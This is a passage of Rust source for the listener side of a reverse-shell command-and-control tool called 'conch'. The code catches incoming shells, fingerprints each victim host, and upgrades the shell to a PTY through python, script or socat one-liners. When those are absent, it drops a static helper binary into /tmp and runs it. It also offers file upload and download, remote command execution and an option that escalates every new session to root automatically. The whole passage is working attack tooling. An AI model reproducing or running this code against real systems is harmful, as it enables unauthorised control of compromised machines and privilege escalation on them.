//! Reverse-shell handler for `conch listen` (server side).
//!
//! Responsibilities:
//! * bind one or more TCP listeners for reverse shells (and the local control API);
//! * turn every accepted connection into a session (`s1`, `s2`, ...) with metadata,
//!   a capped transcript ring buffer, a per-session log file and a broadcast feed;
//! * probe the new shell (OS / user / host / cwd) and best-effort upgrade Unix shells to a PTY;
//! * serve the newline-delimited JSON control API (`Ping`, `List`, `Get`, `Run`, `Read`,
//!   `Upload`, `Download`, `Kill`, `Attach`).
//!
//! The public API is [`ListenConfig`] and [`run_listener`].

use std::collections::BTreeMap;
use std::io::Write as IoWrite;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, MutexGuard};
use std::time::Duration;

use base64::Engine as _;
use serde_json::{json, Value};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::tcp::{OwnedReadHalf, OwnedWriteHalf};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{broadcast, watch, Mutex as AsyncMutex};
use tokio::task::JoinHandle;
use tokio::time::{timeout as tokio_timeout, Instant};

use crate::protocol::{
    pong, ControlRequest, ControlResponse, DownloadResult, RunResult, SessionInfo, UploadResult,
    DEFAULT_LISTEN, DEFAULT_LOG_DIR, DEFAULT_RUN_TIMEOUT_MS, MAX_RUN_TIMEOUT_MS,
    MIN_RUN_TIMEOUT_MS,
};
use crate::util::{new_nonce, now_unix};
use crate::version::VERSION;

/// Capacity of the in-memory transcript ring buffer kept per session (bytes).
pub const TRANSCRIPT_CAP: usize = 512 * 1024;
/// Default number of transcript bytes returned by `Get` (and its upper bound).
pub const DEFAULT_GET_TRANSCRIPT_BYTES: usize = 16 * 1024;
/// Default number of lines returned by `Read`.
pub const DEFAULT_READ_LINES: usize = 80;
/// Upper bound for `Read { lines }`.
pub const MAX_READ_LINES: usize = 10_000;
/// Capacity (chunks) of the per-session broadcast channel feeding `Run` / `Attach`.
pub const BROADCAST_CAPACITY: usize = 2048;

/// Marker printed by the connect probe.
pub const PROBE_MARKER: &str = "__CONCH_PROBE__";
/// Second probe used on Windows shells (cmd.exe cannot chain the POSIX probe).
const WIN_PROBE_MARKER: &str = "__CONCH_PROBE2__";
/// POSIX-safe probe line sent right after a shell connects.
pub const PROBE_COMMAND: &str = "echo __CONCH_PROBE__; uname -s 2>/dev/null; whoami 2>/dev/null || id -un 2>/dev/null; hostname 2>/dev/null; pwd 2>/dev/null";
/// How long the connect probe waits for the first byte of output.
const PROBE_WAIT: Duration = Duration::from_millis(3000);
/// Idle gap after which probe output is considered complete.
const PROBE_IDLE: Duration = Duration::from_millis(450);
/// Full-TTY upgrade, native strategies tried in order. The first launcher that exists is
/// `exec`'d, so the outer non-PTY shell is replaced and the socket is owned by the PTY:
/// python3 (PATH, /usr/bin, /usr/local/bin) -> python -> script (util-linux) -> script (BSD) ->
/// busybox script -> socat. Prefers bash when present and forces a sane `TERM` so readline,
/// colours and full-screen tools work instead of a `dumb` terminal.
pub const UPGRADE_COMMAND: &str = r#"export TERM="${TERM:-xterm-256color}"; [ "$TERM" = dumb ] && export TERM=xterm-256color; CONCH_SH=/bin/sh; [ -x /bin/bash ] && CONCH_SH=/bin/bash; [ -x /usr/bin/bash ] && CONCH_SH=/usr/bin/bash; if command -v python3 >/dev/null 2>&1; then exec python3 -c 'import pty;pty.spawn("'"$CONCH_SH"'")'; fi; if [ -x /usr/bin/python3 ]; then exec /usr/bin/python3 -c 'import pty;pty.spawn("'"$CONCH_SH"'")'; fi; if [ -x /usr/local/bin/python3 ]; then exec /usr/local/bin/python3 -c 'import pty;pty.spawn("'"$CONCH_SH"'")'; fi; if command -v python >/dev/null 2>&1; then exec python -c 'import pty;pty.spawn("'"$CONCH_SH"'")'; fi; if command -v script >/dev/null 2>&1; then script -qc "$CONCH_SH" /dev/null 2>/dev/null && exit; script -q -c "$CONCH_SH" /dev/null 2>/dev/null && exit; script -q /dev/null "$CONCH_SH" 2>/dev/null && exit; fi; if command -v busybox >/dev/null 2>&1; then busybox script -q -c "$CONCH_SH" /dev/null 2>/dev/null && exit; fi; if command -v socat >/dev/null 2>&1; then exec socat - EXEC:"$CONCH_SH",pty,stderr,setsid,sigint,sane; fi"#;
/// Static PTY launchers embedded in the binary (built from `src/pty/conch-pty.c` with musl).
/// Used as a last resort when the target has no python / script / socat / busybox script
/// (e.g. a bare Alpine or distroless-ish container): conch uploads the helper to /tmp and
/// execs it, which allocates a real PTY and runs bash/sh on it.
const PTY_HELPER_X86_64: &[u8] = include_bytes!("pty/conch-pty-x86_64");
const PTY_HELPER_AARCH64: &[u8] = include_bytes!("pty/conch-pty-aarch64");
const PTY_HELPER_CHUNK: usize = 4096;
const PTY_HELPER_CMD_TIMEOUT_MS: u64 = 15_000;
const UPGRADE_SETTLE_IDLE: Duration = Duration::from_millis(300);
const UPGRADE_SETTLE_MAX: Duration = Duration::from_millis(2500);
const TTY_CHECK_TIMEOUT_MS: u64 = 4000;
/// Default PTY geometry applied after the upgrade; `Attach` and `Resize` update it to the
/// operator's real terminal size.
pub const DEFAULT_PTY_COLS: u16 = 200;
pub const DEFAULT_PTY_ROWS: u16 = 50;
/// TTY check run after the upgrade attempt. Gives the fresh PTY a sane window size first so
/// the line discipline echoes long commands in readable wrapped lines instead of garbage.
pub const TTY_CHECK_COMMAND: &str = "stty cols 200 rows 50 2>/dev/null; tty";
/// Forces a usable `TERM` (a `dumb`/empty TERM means no readline, no colours, no TUI).
const TERM_FIX_COMMAND: &str = "export TERM=\"${TERM:-xterm-256color}\"; [ \"$TERM\" = dumb ] && export TERM=xterm-256color; true";

/// Largest control request line accepted (bytes).
const MAX_CONTROL_LINE: usize = 8 * 1024 * 1024;
/// Bytes of raw data encoded per `printf` append while uploading (512 bytes -> 684 base64 chars).
const UPLOAD_CHUNK_BYTES: usize = 512;
/// Base64 characters sent per upload shell command (keeps each command near 4 KiB).
const UPLOAD_B64_PER_COMMAND: usize = 4096;
const UPLOAD_CMD_TIMEOUT_MS: u64 = 15_000;
const UPLOAD_FINALIZE_TIMEOUT_MS: u64 = 30_000;
const DOWNLOAD_TIMEOUT_MS: u64 = 60_000;
/// Upper bound for the bytes a single `Run` accumulates before trimming older output.
const MAX_RUN_CAPTURE: usize = 16 * 1024 * 1024;

/// Configuration for `conch listen`.
#[derive(Debug, Clone)]
pub struct ListenConfig {
    pub listen: Vec<String>,
    pub control: String,
    pub log_dir: PathBuf,
    pub auto_upgrade: bool,
    /// When true, every new Unix session is escalated autonomously as soon as it connects
    /// (`conch root` runs in the background; the report is written to `<log-dir>/<id>-root.json`).
    pub auto_root: bool,
}

// ---------------------------------------------------------------------------
// Pure helpers (unit-tested below)
// ---------------------------------------------------------------------------

/// Clamp a requested `Run` timeout (milliseconds) into the protocol bounds.
fn effective_timeout_ms(requested: Option<u64>) -> u64 {
    requested
        .unwrap_or(DEFAULT_RUN_TIMEOUT_MS)
        .clamp(MIN_RUN_TIMEOUT_MS, MAX_RUN_TIMEOUT_MS)
}

/// Quote a string for a POSIX shell using single quotes.
fn single_quote(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for c in s.chars() {
        if c == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(c);
        }
    }
    out.push('\'');
    out
}

/// Find the first occurrence of `needle` in `hay`.
fn find_subslice(hay: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || hay.len() < needle.len() {
        return None;
    }
    hay.windows(needle.len()).position(|w| w == needle)
}

/// Trim ASCII spaces / tabs / carriage returns from the end of a byte slice.
fn trim_ascii_end(mut b: &[u8]) -> &[u8] {
    while let Some(&last) = b.last() {
        if last == b' ' || last == b'\t' || last == b'\r' {
            b = &b[..b.len() - 1];
        } else {
            break;
        }
    }
    b
}

/// Does `before` (the text in front of a marker on the same line) look like the shell's
/// echo of an `echo <marker>` command? Such lines must not be mistaken for the marker output.
fn preceded_by_echo(before: &[u8]) -> bool {
    let t = trim_ascii_end(before);
    if t.len() < 4 {
        return false;
    }
    t[t.len() - 4..].eq_ignore_ascii_case(b"echo")
}

/// Locate the line that is the *output* of `echo <begin>` and return the offset of the first
/// byte after that line's newline.
///
/// Works for a basic shell (with or without a prompt prefix on the line), a PTY that echoes
/// input (`echo <begin>; { ...` ends with `{`, not with the marker) and Windows `cmd.exe`
/// (`echo <begin> & ...` prints the marker with a trailing space).
fn find_begin_content(buf: &[u8], begin: &str) -> Option<usize> {
    let marker = begin.as_bytes();
    if marker.is_empty() {
        return None;
    }
    let mut pos = 0usize;
    while pos < buf.len() {
        let (line_end, next, complete) = match buf[pos..].iter().position(|&b| b == b'\n') {
            Some(rel) => (pos + rel, pos + rel + 1, true),
            None => (buf.len(), buf.len(), false),
        };
        let line = trim_ascii_end(&buf[pos..line_end]);
        if line.len() >= marker.len() && line.ends_with(marker) {
            let before = &line[..line.len() - marker.len()];
            if !preceded_by_echo(before) {
                // The line must be terminated by a newline before it can be trusted: an
                // incomplete trailing line may still grow (e.g. the echoed `echo <begin>;`).
                return if complete { Some(next) } else { None };
            }
        }
        pos = next;
        if !complete {
            break;
        }
    }
    None
}

/// Outcome of scanning accumulated output for the `Run` sentinels.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Capture {
    /// Raw text between the begin marker line and the end marker (or everything seen so far).
    text: String,
    /// True when the end marker was found.
    complete: bool,
}

/// Extract the captured output for `begin` / `end` sentinels from `buf`.
fn extract_capture(buf: &[u8], begin: &str, end: &str) -> Capture {
    let Some(start) = find_begin_content(buf, begin) else {
        return Capture {
            text: String::from_utf8_lossy(buf).into_owned(),
            complete: false,
        };
    };
    let rest = &buf[start..];
    match find_subslice(rest, end.as_bytes()) {
        Some(pos) => Capture {
            text: String::from_utf8_lossy(&rest[..pos]).into_owned(),
            complete: true,
        },
        None => Capture {
            text: String::from_utf8_lossy(rest).into_owned(),
            complete: false,
        },
    }
}

/// Keep the capture buffer bounded: drop bytes before the begin marker line when possible,
/// otherwise keep only the newest `MAX_RUN_CAPTURE` bytes.
fn trim_capture(acc: &mut Vec<u8>, begin: &str) {
    if acc.len() <= MAX_RUN_CAPTURE {
        return;
    }
    match find_begin_content(acc, begin) {
        // Keep the begin-marker line so later chunks can still be delimited, and retain
        // only the newest bytes of the content that follows it.
        Some(start) => {
            let keep_rest = MAX_RUN_CAPTURE.saturating_sub(start);
            if acc.len() - start > keep_rest {
                let cut = acc.len() - keep_rest;
                acc.drain(start..cut);
            }
        }
        None => {
            let cut = acc.len() - MAX_RUN_CAPTURE;
            acc.drain(..cut);
        }
    }
}

/// Convert CRLF to LF.
fn normalize_newlines(s: &str) -> String {
    s.replace("\r\n", "\n")
}

/// Final cleanup of captured command output: CRLF -> LF and trailing newlines removed.
fn clean_output(raw: &str) -> String {
    let mut s = normalize_newlines(raw);
    while s.ends_with('\n') || s.ends_with('\r') {
        s.pop();
    }
    s
}

/// Does `s` contain a Windows drive path such as `C:\Users`?
fn has_drive_path(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() < 3 {
        return false;
    }
    for i in 0..=b.len() - 3 {
        if b[i].is_ascii_alphabetic()
            && b[i + 1] == b':'
            && b[i + 2] == b'\\'
            && (i == 0 || !b[i - 1].is_ascii_alphanumeric())
        {
            return true;
        }
    }
    false
}

/// Heuristic: does this probe output look like it came from a Windows shell?
fn looks_windows(s: &str) -> bool {
    let lower = s.to_ascii_lowercase();
    lower.contains("microsoft windows")
        || lower.contains("windows ip configuration")
        || lower.contains("cmd.exe")
        || has_drive_path(s)
}

/// Parsed connect-probe result.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
struct ProbeInfo {
    os: String,
    user: String,
    host: String,
    cwd: String,
}

/// Does this single probe line look like the output of `uname -s`?
fn looks_like_uname(line: &str) -> bool {
    let lower = line.trim().to_ascii_lowercase();
    const NAMES: [&str; 10] = [
        "linux", "darwin", "freebsd", "openbsd", "netbsd", "sunos", "aix", "hp-ux", "mingw",
        "cygwin",
    ];
    NAMES.iter().any(|n| lower.starts_with(n))
}

/// Map a `uname -s` value to the protocol's `os` vocabulary.
fn classify_uname(uname: &str) -> &'static str {
    let u = uname.trim();
    if u.is_empty() {
        return "unknown";
    }
    if u.to_ascii_lowercase().contains("windows") {
        return "windows";
    }
    "unix"
}

/// Parse the output of [`PROBE_COMMAND`] into OS / user / host / cwd.
fn parse_probe(raw: &str) -> ProbeInfo {
    let norm = normalize_newlines(raw).replace('\r', "\n");
    let lines: Vec<&str> = norm.lines().collect();
    let mut marker_idx: Option<usize> = None;
    let mut marker_has_rest = false;
    for (i, line) in lines.iter().enumerate() {
        let t = line.trim();
        if t == PROBE_MARKER {
            marker_idx = Some(i);
            break;
        }
        if let Some(rest) = t.strip_prefix(PROBE_MARKER) {
            if rest.starts_with(';') || rest.starts_with(' ') {
                marker_idx = Some(i);
                marker_has_rest = !rest.trim_start_matches([';', ' ']).is_empty();
                break;
            }
        }
        if let Some(before) = t.strip_suffix(PROBE_MARKER) {
            let before = before.trim_end();
            if !before.to_ascii_lowercase().ends_with("echo") {
                marker_idx = Some(i);
                break;
            }
        }
    }
    // cmd.exe echoes the whole probe line, so the marker is followed by `; uname ...`.
    if marker_has_rest || looks_windows(&norm) {
        return ProbeInfo {
            os: "windows".into(),
            ..Default::default()
        };
    }
    let Some(idx) = marker_idx else {
        return ProbeInfo {
            os: "unknown".into(),
            ..Default::default()
        };
    };
    let after: Vec<&str> = lines[idx + 1..]
        .iter()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty())
        .take(8)
        .collect();
    let (uname, user, host, cwd) = if after.len() >= 4 {
        (after[0], after[1], after[2], after[3])
    } else {
        let path_line = after.iter().copied().find(|l| l.starts_with('/'));
        let others: Vec<&str> = after
            .iter()
            .copied()
            .filter(|l| !l.starts_with('/'))
            .collect();
        let cwd = path_line.unwrap_or("");
        match others.len() {
            0 => ("", "", "", cwd),
            1 => {
                if looks_like_uname(others[0]) {
                    (others[0], "", "", cwd)
                } else {
                    ("", others[0], "", cwd)
                }
            }
            2 => ("", others[0], others[1], cwd),
            _ => (others[0], others[1], others[2], cwd),
        }
    };
    let mut os = classify_uname(uname);
    if os == "unknown" && cwd.starts_with('/') {
        os = "unix";
    }
    ProbeInfo {
        os: os.into(),
        user: user.into(),
        host: host.into(),
        cwd: cwd.into(),
    }
}

/// Parse the second (Windows) probe output: `(user, host, cwd)`.
fn parse_windows_probe(raw: &str) -> (String, String, String) {
    let norm = normalize_newlines(raw).replace('\r', "\n");
    let lines: Vec<&str> = norm.lines().collect();
    let mut idx = None;
    for (i, line) in lines.iter().enumerate() {
        let t = line.trim();
        if t == WIN_PROBE_MARKER || t.starts_with(WIN_PROBE_MARKER) {
            idx = Some(i);
            break;
        }
        if let Some(before) = t.strip_suffix(WIN_PROBE_MARKER) {
            let before = before.trim_end();
            if !before.to_ascii_lowercase().ends_with("echo") {
                idx = Some(i);
                break;
            }
        }
    }
    let Some(i) = idx else {
        return (String::new(), String::new(), String::new());
    };
    let after: Vec<&str> = lines[i + 1..]
        .iter()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty())
        .take(3)
        .collect();
    let get = |n: usize| after.get(n).map(|s| (*s).to_string()).unwrap_or_default();
    (get(0), get(1), get(2))
}

/// Does the output of `tty` indicate a terminal device?
fn looks_like_tty(output: &str) -> bool {
    output.lines().any(|l| {
        let t = l.trim();
        t.starts_with("/dev/") && !t.contains(char::is_whitespace)
    })
}

/// Split the trailing `__CONCH_RC__<n>` status line from a download capture.
fn split_rc(output: &str) -> (String, Option<i32>) {
    let marker = "__CONCH_RC__";
    let mut rc = None;
    let mut cut = output.len();
    let mut offset = 0usize;
    for line in output.split_inclusive('\n') {
        let t = line.trim();
        if let Some(rest) = t.strip_prefix(marker) {
            rc = rest.trim().parse::<i32>().ok();
            cut = offset;
        }
        offset += line.len();
    }
    (output[..cut].trim_end_matches('\n').to_string(), rc)
}

/// Capped transcript ring buffer.
#[derive(Debug)]
struct Transcript {
    buf: Vec<u8>,
    cap: usize,
}

impl Transcript {
    fn new(cap: usize) -> Self {
        Self {
            buf: Vec::new(),
            cap,
        }
    }

    fn push(&mut self, data: &[u8]) {
        self.buf.extend_from_slice(data);
        if self.buf.len() > self.cap {
            let excess = self.buf.len() - self.cap;
            self.buf.drain(..excess);
        }
    }

    fn tail_bytes(&self, n: usize) -> &[u8] {
        let start = self.buf.len().saturating_sub(n);
        &self.buf[start..]
    }
}

// ---------------------------------------------------------------------------
// Sessions
// ---------------------------------------------------------------------------

/// State shared by the reader task, the command lock and the control API.
struct Inner {
    info: SessionInfo,
    transcript: Transcript,
    log: Option<std::fs::File>,
    tx: Option<broadcast::Sender<Vec<u8>>>,
}

struct Session {
    key: u64,
    id: String,
    inner: Mutex<Inner>,
    /// Write half of the shell socket; `None` after shutdown.
    writer: AsyncMutex<Option<OwnedWriteHalf>>,
    /// Serialises whole commands (Run, Upload, Download, probe, upgrade) per session.
    cmd_lock: AsyncMutex<()>,
    reader: Mutex<Option<JoinHandle<()>>>,
    setup: Mutex<Option<JoinHandle<()>>>,
}

fn lock_unpoisoned<T>(m: &Mutex<T>) -> MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
}

impl Session {
    fn lock_inner(&self) -> MutexGuard<'_, Inner> {
        lock_unpoisoned(&self.inner)
    }

    fn id(&self) -> String {
        self.id.clone()
    }

    fn info(&self) -> SessionInfo {
        self.lock_inner().info.clone()
    }

    fn update_info(&self, f: impl FnOnce(&mut SessionInfo)) {
        let mut inner = self.lock_inner();
        f(&mut inner.info);
    }

    fn subscribe(&self) -> Option<broadcast::Receiver<Vec<u8>>> {
        self.lock_inner().tx.as_ref().map(|tx| tx.subscribe())
    }

    /// Drop the broadcast sender so `Run` / `Attach` subscribers observe `Closed`.
    fn close_broadcast(&self) {
        self.lock_inner().tx = None;
    }

    /// Reader task hook: append to transcript + log file, update counters, broadcast.
    fn on_data(&self, data: &[u8]) {
        if data.is_empty() {
            return;
        }
        let mut inner = self.lock_inner();
        inner.transcript.push(data);
        if let Some(log) = inner.log.as_mut() {
            let _ = log.write_all(data);
            let _ = log.flush();
        }
        inner.info.bytes_rx = inner.info.bytes_rx.saturating_add(data.len() as u64);
        inner.info.last_activity = now_unix();
        if let Some(tx) = inner.tx.as_ref() {
            // No receivers is fine; a full channel only lags slow subscribers.
            let _ = tx.send(data.to_vec());
        }
    }

    /// Serialised write to the shell socket.
    async fn write_bytes(&self, data: &[u8]) -> Result<(), String> {
        if data.is_empty() {
            return Ok(());
        }
        {
            let mut guard = self.writer.lock().await;
            let Some(writer) = guard.as_mut() else {
                return Err("session closed".into());
            };
            writer
                .write_all(data)
                .await
                .map_err(|e| format!("write to session failed: {e}"))?;
            let _ = writer.flush().await;
        }
        let mut inner = self.lock_inner();
        inner.info.bytes_tx = inner.info.bytes_tx.saturating_add(data.len() as u64);
        inner.info.last_activity = now_unix();
        Ok(())
    }

    /// Last `max_bytes` bytes of the transcript as text (CRLF normalised).
    fn transcript_tail(&self, max_bytes: usize) -> String {
        let raw = {
            let inner = self.lock_inner();
            inner.transcript.tail_bytes(max_bytes).to_vec()
        };
        normalize_newlines(&String::from_utf8_lossy(&raw))
    }

    /// Last `n` lines of the transcript and how many lines were returned.
    fn transcript_lines(&self, n: usize) -> (String, usize) {
        if n == 0 {
            return (String::new(), 0);
        }
        let text = self.transcript_tail(TRANSCRIPT_CAP);
        let trimmed = text.trim_end_matches('\n');
        if trimmed.is_empty() {
            return (String::new(), 0);
        }
        let all: Vec<&str> = trimmed.split('\n').collect();
        let start = all.len().saturating_sub(n);
        let picked = &all[start..];
        (picked.join("\n"), picked.len())
    }

    /// Close the socket, stop background tasks and wake subscribers. The log file is kept.
    async fn shutdown(&self) {
        {
            let mut guard = self.writer.lock().await;
            if let Some(mut writer) = guard.take() {
                let _ = writer.shutdown().await;
            }
        }
        if let Some(handle) = lock_unpoisoned(&self.reader).take() {
            handle.abort();
        }
        if let Some(handle) = lock_unpoisoned(&self.setup).take() {
            handle.abort();
        }
        self.close_broadcast();
    }

    /// Run one command while the caller already holds `cmd_lock`.
    ///
    /// Unix payload (three lines; the brace group keeps `cd` / variable changes in the
    /// current shell and tolerates trailing `;`, `&` and `#` comments):
    /// ```text
    /// echo __CONCH_BEGIN_<nonce>__; { <command>
    /// }; echo __CONCH_END_<nonce>__
    /// ```
    /// Windows payload: `echo __CONCH_BEGIN_<nonce>__ & <command> & echo __CONCH_END_<nonce>__`.
    async fn run_locked(&self, command: &str, timeout: Duration) -> Result<RunResult, String> {
        if command.trim().is_empty() {
            return Ok(RunResult {
                session: self.id(),
                command: command.to_string(),
                output: String::new(),
                duration_ms: 0,
                timed_out: false,
            });
        }
        let nonce = new_nonce();
        let begin = format!("__CONCH_BEGIN_{nonce}__");
        let end = format!("__CONCH_END_{nonce}__");
        let windows = self.lock_inner().info.os == "windows";
        let payload = if windows {
            format!("echo {begin} & {command} & echo {end}\r\n")
        } else {
            format!("echo {begin}; {{ {command}\n}}; echo {end}\n")
        };
        // Subscribe before writing so no output can be missed.
        let mut rx = self
            .subscribe()
            .ok_or_else(|| "session closed".to_string())?;
        let start = Instant::now();
        self.write_bytes(payload.as_bytes()).await?;
        self.update_info(|info| info.commands = info.commands.saturating_add(1));

        let deadline = start + timeout;
        let mut acc: Vec<u8> = Vec::new();
        let mut timed_out = false;
        let mut complete = false;
        loop {
            let remaining = deadline.saturating_duration_since(Instant::now());
            if remaining.is_zero() {
                timed_out = true;
                break;
            }
            match tokio_timeout(remaining, rx.recv()).await {
                Err(_) => {
                    timed_out = true;
                    break;
                }
                Ok(Ok(chunk)) => {
                    acc.extend_from_slice(&chunk);
                    trim_capture(&mut acc, &begin);
                    if extract_capture(&acc, &begin, &end).complete {
                        complete = true;
                        break;
                    }
                }
                Ok(Err(broadcast::error::RecvError::Lagged(_))) => continue,
                Ok(Err(broadcast::error::RecvError::Closed)) => break,
            }
        }
        let capture = extract_capture(&acc, &begin, &end);
        Ok(RunResult {
            session: self.id(),
            command: command.to_string(),
            output: clean_output(&capture.text),
            duration_ms: start.elapsed().as_millis() as u64,
            timed_out: timed_out && !complete,
        })
    }
}

// ---------------------------------------------------------------------------
// Connect probe + auto PTY upgrade
// ---------------------------------------------------------------------------

/// Collect broadcast chunks until `max_wait` passes without any data, or until an idle gap
/// of `idle` follows the first chunk.
async fn collect_idle(
    rx: &mut broadcast::Receiver<Vec<u8>>,
    max_wait: Duration,
    idle: Duration,
) -> Vec<u8> {
    const MAX_COLLECT: usize = 64 * 1024;
    let mut out = Vec::new();
    let first_deadline = Instant::now() + max_wait;
    loop {
        let now = Instant::now();
        let limit = if out.is_empty() {
            first_deadline
        } else {
            now + idle
        };
        let remaining = limit.saturating_duration_since(now);
        if remaining.is_zero() {
            break;
        }
        match tokio_timeout(remaining, rx.recv()).await {
            Err(_) => break,
            Ok(Ok(chunk)) => {
                out.extend_from_slice(&chunk);
                if out.len() >= MAX_COLLECT {
                    out.truncate(MAX_COLLECT);
                    break;
                }
            }
            Ok(Err(broadcast::error::RecvError::Lagged(_))) => continue,
            Ok(Err(broadcast::error::RecvError::Closed)) => break,
        }
    }
    out
}

/// Does the probe marker already appear as *output* in `buf`?
///
/// Interactive shells (bash -i, cmd.exe, PTY line disciplines) echo the probe line long before
/// the commands in it have run, so an echoed `echo __CONCH_PROBE__; uname ...` line must not
/// count as the marker: the real marker output is a line that is (or starts / ends with) the
/// marker itself.
fn probe_marker_seen(buf: &[u8], marker: &str) -> bool {
    let text = String::from_utf8_lossy(buf);
    text.lines().any(|line| {
        let t = line.trim();
        if t.is_empty() || t.to_ascii_lowercase().starts_with("echo ") {
            return false;
        }
        t == marker || t.starts_with(marker) || t.ends_with(marker)
    })
}

/// Collect a probe response.
///
/// * waits up to `max_wait` for the first output;
/// * once the shell has started answering, keeps waiting for the probe marker (up to three
///   times `max_wait`) because slow/loaded targets echo the probe line first and only run the
///   commands afterwards;
/// * after the marker has been seen, stops `idle` after the last chunk (or after `max_wait * 3`
///   when the marker never shows up).
async fn probe_collect(
    rx: &mut broadcast::Receiver<Vec<u8>>,
    marker: &str,
    max_wait: Duration,
    idle: Duration,
) -> Vec<u8> {
    const MAX_COLLECT: usize = 64 * 1024;
    let mut out = Vec::new();
    let start = Instant::now();
    let mut last_data: Option<Instant> = None;
    loop {
        let now = Instant::now();
        let limit = match (probe_marker_seen(&out, marker), last_data) {
            (true, Some(t)) => t + idle,
            (_, None) => start + max_wait,
            (false, Some(_)) => start + max_wait * 3,
        };
        let remaining = limit.saturating_duration_since(now);
        if remaining.is_zero() {
            break;
        }
        match tokio_timeout(remaining, rx.recv()).await {
            Err(_) => break,
            Ok(Ok(chunk)) => {
                out.extend_from_slice(&chunk);
                last_data = Some(Instant::now());
                if out.len() >= MAX_COLLECT {
                    out.truncate(MAX_COLLECT);
                    break;
                }
            }
            Ok(Err(broadcast::error::RecvError::Lagged(_))) => continue,
            Ok(Err(broadcast::error::RecvError::Closed)) => break,
        }
    }
    out
}

/// Send the probe line and gather whatever comes back (never fails the session).
async fn probe_raw(session: &Session) -> Option<String> {
    let mut rx = session.subscribe()?;
    session
        .write_bytes(format!("{PROBE_COMMAND}\n").as_bytes())
        .await
        .ok()?;
    let raw = probe_collect(&mut rx, PROBE_MARKER, PROBE_WAIT, PROBE_IDLE).await;
    Some(String::from_utf8_lossy(&raw).into_owned())
}

/// Second probe for cmd.exe shells: `whoami`, `hostname`, `cd`.
async fn probe_windows_details(session: &Session) -> (String, String, String) {
    let Some(mut rx) = session.subscribe() else {
        return (String::new(), String::new(), String::new());
    };
    let line = format!("echo {WIN_PROBE_MARKER} & whoami & hostname & cd\n");
    if session.write_bytes(line.as_bytes()).await.is_err() {
        return (String::new(), String::new(), String::new());
    }
    let raw = probe_collect(&mut rx, WIN_PROBE_MARKER, PROBE_WAIT, PROBE_IDLE).await;
    parse_windows_probe(&String::from_utf8_lossy(&raw))
}

/// Run the TTY probe: is the session's shell on a PTY right now?
async fn is_tty_now(session: &Session) -> bool {
    match session
        .run_locked(
            TTY_CHECK_COMMAND,
            Duration::from_millis(TTY_CHECK_TIMEOUT_MS),
        )
        .await
    {
        Ok(check) => !check.timed_out && looks_like_tty(&check.output),
        Err(_) => false,
    }
}

/// Mark a session as a PTY session and apply the default window size.
async fn mark_pty(session: &Session, upgraded: bool) {
    let _ = session
        .run_locked(
            TTY_CHECK_COMMAND,
            Duration::from_millis(TTY_CHECK_TIMEOUT_MS),
        )
        .await;
    // The shell that was just upgraded may be a root shell (conch root / --auto-root upgrade the
    // root shell in place): refresh the user name so `conch ls` / `get` show who owns it now.
    if let Ok(who) = session
        .run_locked("id -un 2>/dev/null", Duration::from_millis(3000))
        .await
    {
        let name = who.output.lines().next().unwrap_or("").trim();
        if !who.timed_out
            && !name.is_empty()
            && name.len() <= 64
            && !name.chars().any(char::is_whitespace)
        {
            let name = name.to_string();
            session.update_info(|info| info.user = name);
        }
    }
    session.update_info(|info| {
        info.tty = true;
        info.shell = "pty".into();
        info.upgraded = upgraded;
    });
}

/// Last-resort full-TTY upgrade for minimal Linux targets (no python / script / socat):
/// upload the embedded static PTY helper for the target's architecture to /tmp, make it
/// executable and run it. Returns true when the session is a PTY afterwards.
async fn try_helper_upgrade(session: &Session) -> bool {
    let arch = match session
        .run_locked(
            "uname -m 2>/dev/null || echo unknown",
            Duration::from_millis(4000),
        )
        .await
    {
        Ok(r) if !r.timed_out => r.output.trim().to_ascii_lowercase(),
        _ => return false,
    };
    let bytes: &[u8] = match arch.as_str() {
        "x86_64" | "amd64" => PTY_HELPER_X86_64,
        "aarch64" | "arm64" => PTY_HELPER_AARCH64,
        _ => return false,
    };
    let remote = format!("/tmp/.conch-pty-{}", new_nonce());
    let b64 = format!("{remote}.b64");
    let encoded = base64::engine::general_purpose::STANDARD.encode(bytes);
    let mut first = true;
    for chunk in encoded.as_bytes().chunks(PTY_HELPER_CHUNK) {
        let Ok(piece) = std::str::from_utf8(chunk) else {
            return false;
        };
        let op = if first { ">" } else { ">>" };
        let cmd = format!("printf '%s' '{piece}' {op} {b64}");
        match session
            .run_locked(&cmd, Duration::from_millis(PTY_HELPER_CMD_TIMEOUT_MS))
            .await
        {
            Ok(r) if !r.timed_out => {}
            _ => return false,
        }
        first = false;
    }
    let finalize = format!(
        "rm -f {remote}; (base64 -d < {b64} > {remote} 2>/dev/null || base64 --decode < {b64} > {remote} 2>/dev/null || base64 -D < {b64} > {remote} 2>/dev/null || openssl base64 -d -in {b64} -out {remote} 2>/dev/null || busybox base64 -d < {b64} > {remote} 2>/dev/null); \
         chmod +x {remote} 2>/dev/null; rm -f {b64}; if [ -s {remote} ]; then echo __CONCH_HELPER_READY__; fi"
    );
    match session
        .run_locked(&finalize, Duration::from_millis(30_000))
        .await
    {
        Ok(r) if r.output.contains("__CONCH_HELPER_READY__") => {}
        _ => return false,
    }
    let Some(mut rx) = session.subscribe() else {
        return false;
    };
    // Not `exec`: if the helper cannot run (e.g. /tmp mounted noexec) the outer shell survives.
    if session
        .write_bytes(format!("{remote}\n").as_bytes())
        .await
        .is_err()
    {
        return false;
    }
    let _ = collect_idle(&mut rx, UPGRADE_SETTLE_MAX, UPGRADE_SETTLE_IDLE).await;
    is_tty_now(session).await
}

/// When the session already has a TTY but its shell is not bash (e.g. the `/bin/sh` a rootify
/// recipe leaves behind after replacing the upgraded bash), replace it in place with an
/// interactive bash on the same PTY (`exec bash -i`). Returns true only when the shell actually
/// became bash — targets without bash keep their existing TTY shell untouched.
async fn try_bash_on_tty(session: &Session) -> bool {
    const BASH_PROBE: &str = "printf '%s' \"${BASH_VERSION:-}\"";
